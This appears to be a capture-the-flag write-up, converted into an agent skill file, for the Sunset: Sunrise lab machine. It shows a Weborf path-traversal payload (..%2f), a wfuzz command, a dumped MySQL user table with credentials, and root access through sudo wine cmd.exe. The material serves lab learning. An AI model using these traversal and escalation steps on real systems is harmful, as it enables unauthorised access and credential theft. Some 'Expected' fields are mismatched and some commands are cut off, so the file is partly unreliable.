---
id: challenge-sunset-sunrise-e41240
name: Sunset: Sunrise
description: A quick nmap over all ports only revealed 22, 80, 3306 and 8080 open. No FTP this time. Port 80 is hosting some sort of default nginx file, while 8080 seems to be hosting the var/www folder using something called Weborf/0.12.2. It showed html/ and when I clicked through, it contained index.nginx-debian.html that showed the same content as port 80. Looking up Weborf with that version, it is vulnerable to path traversal when using encoding slashes, and testing this proved I could navigate throughout the machine.
category: web
triggers: [sunset sunrise, path_traversal, unknown, sunset, sunrise]
tools: [nmap, dirb, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: chrispritchard-ctf-writeups-137d1a6744bb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Sunset: Sunrise

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-137d1a6744bb.json` (`TECH-73E3AC4860D84A12`)
**Source validation:** `imported`

## When to use

- Sunset: Sunrise
- path_traversal
- Unknown

## Steps

### 1. Exploring and wfuzz

I browsed around the machine, but couldn't find anything. I could reach the weborf home directory, but couldn't see anything in there. Following a hint, I decided to use wfuzz on it. The path to show the directory was http://{target_ip}:8080/..%2f..%2fhome%2fweborf%2f, and a useful wordlist for local user directory fuzzing is /usr/share/wordlists/dirb/common.txt on kali. The following wfuzz command found several files: wfuzz -w /usr/share/wordlists/dirb/common.txt --sc 200 http://{target_ip}:8 Documented artifact: ******************************************************** * Wfuzz 2.4 - The Web Fuzzer * ******************************************************** Target: http://{target_ip}:8080/..%2f..%2fhome%2fweborf%2fFUZZ Total requests: 4614 =================================================================== ID Response Lines Word Chars Payload =================================================================== 000000001: 200 2 L 18 W 439 Ch "" 000000003: 200 113 L 483 W 3526 Ch ".bashrc"

**Expected:** show databases; ALTER USER 'weborf'@'localhost' IDENTIFIED BY 'iheartrainbows44';

### 2. Mysql and sunrise

Once in as weborb, I looked around. Couldn't sudo -l, and my already thorough exploration told me little else was around. However, the entry above from the history table told me that while weborf couldn't connect to sql remotely, it could locally. mysql -p plus the same password iheartrainbows44 got me in to mysql, and I selected from the users table: I was able to use the above password to su sunrise. Documented artifact: MariaDB [(none)]> select user, password from mysql.user; +---------+-------------------------------------------+ | user | password | +---------+-------------------------------------------+ | root | *C7B6683EEB8FF8329D8390574FAA04DD04B87C58 | | sunrise | thefutureissobrightigottawearshades | | weborf | *A76018C6BB42E371FD7B71D2EC6447AE6E37DB28 | +---------+-------------------------------------------+ 3 rows in set (0.000 sec) MariaDB [(none)]>

### 3. Wine, CMD.exe, type

sudo -l revealed that sunrise could run /usr/bin/wine, a program for running windows executables under windows. Inside the sunrise home directory I had already discovered .wine, containing a windows file system. Using sudo /usr/bin/wine cmd.exe I was able to start a windows command prompt, helpfully running as root on the windows system. I had also discovered that the z: wine drive was hosting the linux file system, so used window's equivalent of cat, type.exe to read the root flag (after using Documented artifact: Z:\>cd root Z:\root>type root.txt ^^ @@@@@@@@@ ^^ ^^ @@@@@@@@@@@@@@@ @@@@@@@@@@@@@@@@@@ ^^ @@@@@@@@@@@@@@@@@@@@ ~~~~ ~~ ~~~~~ ~~~~~~~~ ~~ &&&&&&&&&&&&&&&&&&&& ~~~~~~~ ~~~~~~~~~~~ ~~~ ~ ~~ ~ ~ ~~~~~~~~~~~~~~~~~~~~ ~ ~~ ~~ ~ ~ ~~ ~~ ~~ ~~ ~~~~~~~~~~~~~ ~~~~ ~ ~~~ ~ ~~~ ~ ~~ ~ ~~ ~ ~ ~~~~~~ ~~ ~~~ ~~ ~ ~~ ~~ ~ ~ ~ ~ ~ ~ ~~ ~~~~~~ ~ ~~ ~ ~~ ~ ~ ~ ~ ~~ ~ ~ Thanks for playing! - Felipe Winsnes (@whitecr0wz) 24edb59d21c273c033aa6f1689b0b18c Z:\root>

**Expected:** revealed that sunrise could run /usr/bin/wine, a program for running windows executables under windows.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
